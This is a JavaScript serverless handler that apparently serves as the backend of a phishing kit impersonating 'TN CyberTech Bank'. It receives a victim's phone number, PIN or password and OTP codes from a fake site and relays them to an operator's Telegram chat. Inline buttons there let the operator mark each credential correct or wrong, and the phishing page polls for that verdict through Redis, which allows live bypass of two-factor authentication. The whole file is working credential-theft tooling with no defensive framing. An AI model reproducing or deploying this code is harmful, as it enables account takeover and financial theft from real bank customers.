import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

export default async function handler(req, res) {
    const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!TELEGRAM_TOKEN || !CHAT_ID) {
        return res.status(500).json({ error: "Missing Telegram Env Vars" });
    }

    // 1. WEBSITE POLLING
    if (req.method === 'GET') {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');

        const { userId, type } = req.query;
        const key = `tn_status_${userId}_${type}`;

        try {
            const status = await redis.get(key) || 'pending';
            if (status !== 'pending') await redis.del(key);
            return res.status(200).json({ status });
        } catch (error) {
            return res.status(200).json({ status: 'pending' });
        }
    }

    // 2. POST REQUESTS
    if (req.method === 'POST') {
        try {
            const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;

            // A. TELEGRAM BUTTON CLICKED
            if (body.callback_query) {
                const callback = body.callback_query;
                const parts = callback.data.split('_');
                const action = parts[0]; // approve, reject, wrongOTP, wrongPIN
                const type = parts[1];   // LOGIN, OTP
                const userId = parts[2];

                const key = `tn_status_${userId}_${type}`;
                let newStatus = 'rejected';
                let statusText = `\n\n❌ <b>REJECTED</b>`;

                if (action === 'approve') {
                    newStatus = 'approved';
                    statusText = `\n\n✅ <b>APPROVED</b>`;
                } else if (action === 'wrongOTP') {
                    newStatus = 'rejected_otp';
                    statusText = `\n\n❌ <b>WRONG OTP</b>`;
                } else if (action === 'wrongPIN') {
                    newStatus = 'rejected_pin';
                    statusText = `\n\n❌ <b>WRONG PIN</b>`;
                }

                await redis.set(key, newStatus, { ex: 600 });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: callback.message.chat.id,
                        message_id: callback.message.message_id,
                        text: callback.message.text + statusText,
                        parse_mode: 'HTML'
                    })
                });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ callback_query_id: callback.id })
                });

                return res.status(200).send('OK');
            }

            // B. WEBSITE SENDING DATA
            if (body.action === 'send') {
                const { type, userId, data } = body;
                const time = new Date().toLocaleString('en-GB');

                await redis.set(`tn_status_${userId}_${type}`, 'pending', { ex: 600 });

                let message = `# TN CyberTech Bank - ${type}\n\n`;
                message += `<b>Identifier/Phone:</b> ${data.phone}\n`;
                if (type === 'LOGIN') message += `<b>PIN/Password:</b> <code>${data.value}</code>\n`;
                if (type === 'OTP') message += `<b>OTP Code:</b> <code>${data.value}</code>\n`;
                message += `<b>Time:</b> ${time}\n`;

                let keyboard;
                if (type === 'OTP') {
                    keyboard = {
                        inline_keyboard: [
                            [{ text: `✅ Correct OTP`, callback_data: `approve_${type}_${userId}` }],
                            [{ text: `❌ Wrong OTP`, callback_data: `wrongOTP_${type}_${userId}` }],
                            [{ text: `❌ Wrong PIN`, callback_data: `wrongPIN_${type}_${userId}` }]
                        ]
                    };
                } else {
                    keyboard = {
                        inline_keyboard: [
                            [{ text: `✅ Correct PIN`, callback_data: `approve_${type}_${userId}` }],
                            [{ text: `❌ Wrong PIN`, callback_data: `reject_${type}_${userId}` }]
                        ]
                    };
                }

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: CHAT_ID,
                        text: message,
                        parse_mode: 'HTML',
                        reply_markup: keyboard
                    })
                });

                return res.status(200).json({ success: true });
            }
        } catch (error) {
            return res.status(500).json({ error: error.message });
        }
    }

    return res.status(405).json({ error: 'Method not allowed' });
}
